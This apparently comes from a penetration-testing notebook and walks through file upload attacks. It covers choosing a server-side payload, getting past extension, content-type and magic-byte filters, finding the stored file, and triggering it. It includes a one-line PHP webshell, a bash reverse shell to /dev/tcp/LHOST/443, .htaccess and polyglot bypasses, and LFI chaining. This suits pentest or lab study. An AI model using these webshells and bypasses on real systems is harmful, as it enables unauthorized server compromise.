---
tags: [web]
---
# File Upload Attacks

> If you can upload a file the server will *execute*, you have a shell. The whole game is bypassing the filter
> and finding where the file lands.
> Related: [[Web MOC]] · [[Reverse and Bind Shells]] · [[Local and Remote File Inclusion]] · [[CMS Enumeration]]

## The mechanism
An upload feature (avatar, document, import) saves your file to disk. If the file is a server-side script
(`.php`, `.aspx`, `.jsp`) **and** it lands somewhere the web server executes, browsing to it runs your code.
Defenders try to block this with filters; you defeat the filter.

## Step 1 — what will execute here?
Match the payload to the stack (from [[Web MOC]] fingerprinting):
- PHP site → `.php` (also `.phtml`, `.php3/4/5`, `.phar`, `.pht`)
- IIS/ASP.NET → `.aspx`, `.asp`, `.ashx`, `.config` (web.config trick)
- Java/Tomcat → `.jsp`, or a `.war` via the manager
- CGI → `.cgi`, `.pl`

## Step 2 — the payload
Minimal webshell (then browse to run commands):
```php
<?php system($_GET['c']); ?>          // browse: /uploads/sh.php?c=id
```
Better, go straight to a reverse shell — use a full one (pentestmonkey `php-reverse-shell.php`) or trigger from
the webshell: `?c=bash -c 'bash -i >%26 /dev/tcp/LHOST/443 0>%261'`. → [[Reverse and Bind Shells]]
For ASP.NET/JSP use `msfvenom` payloads or the corresponding webshell.

## Step 3 — bypass the filter
| Filter | Bypass |
|---|---|
| Extension blocklist | Alt extensions: `.phtml .php5 .pHp .phar .pht` (case, variants) |
| Extension allowlist (`.jpg`) | Double ext `shell.php.jpg`, null byte `shell.php%00.jpg` (old), trailing dot/space |
| Content-Type check | Set `Content-Type: image/png` in the request (Burp) while body is PHP |
| Magic-byte check | Prepend real magic bytes: `GIF89a;<?php system($_GET['c']);?>` |
| Image validation (getimagesize) | Embed PHP in EXIF of a real image; or polyglot GIF/PHP |
| `.htaccess` allowed | Upload `.htaccess` making `.jpg` run as PHP: `AddType application/x-httpd-php .jpg` |
| IIS | Upload `web.config` with embedded ASP for RCE |

Use **Burp Repeater** to tweak filename/Content-Type/body and resend quickly.

## Step 4 — find where it landed
The upload rarely tells you the URL. Hunt it:
- Common dirs: `/uploads/`, `/files/`, `/images/`, `/avatars/`, `/documents/`.
- Content-discover the upload dir. → [[Web Content Discovery]]
- Sometimes the response or a later page links/embeds the file — read the source.
- Renamed to a hash/timestamp? Check if the response returns the new name.

## Step 5 — trigger
Browse to the file. PHP webshell → `?c=<cmd>`. Reverse shell payload → start your listener first, then request
the file. → [[Reverse and Bind Shells]]

## Chaining with LFI
If the upload is stored but **not executed** (wrong dir/extension), you can still win by **including** it via
an [[Local and Remote File Inclusion|LFI]]: upload PHP inside a `.jpg`, then `?page=/uploads/shell.jpg`.

## CMS shortcut
On WordPress/Joomla/Drupal, "upload" often means "edit a theme/plugin PHP as admin" — same outcome, no filter.
→ [[CMS Enumeration]]

## Pitfalls  #rabbit-hole
- Upload succeeds but file isn't in an executable dir → chain with LFI, or find an exec path.
- Right extension, wrong stack (uploading `.php` to an ASP.NET box) → nothing runs.
- Not finding the upload location → dir-bust the likely folders; check the page source.
- Forgetting to start the listener before triggering a reverse shell.
